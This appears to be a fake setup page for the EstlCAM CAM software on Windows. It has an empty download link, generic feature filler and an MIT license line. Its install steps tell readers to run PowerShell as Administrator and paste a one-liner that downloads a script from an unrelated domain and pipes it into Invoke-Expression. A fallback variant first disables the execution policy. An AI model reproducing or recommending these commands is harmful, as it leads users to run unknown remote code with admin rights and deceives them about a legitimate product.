# EstlCAM Windows Setup Notes

**Download:** [Get Windows installer →]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core EstlCAM features on Windows desktop
- Install and configure EstlCAM for daily use
- Import, edit, and export with EstlCAM tools
- Tune settings and profiles inside EstlCAM
- Integrate EstlCAM into your existing workflow

## License

MIT. See `LICENSE.txt`.
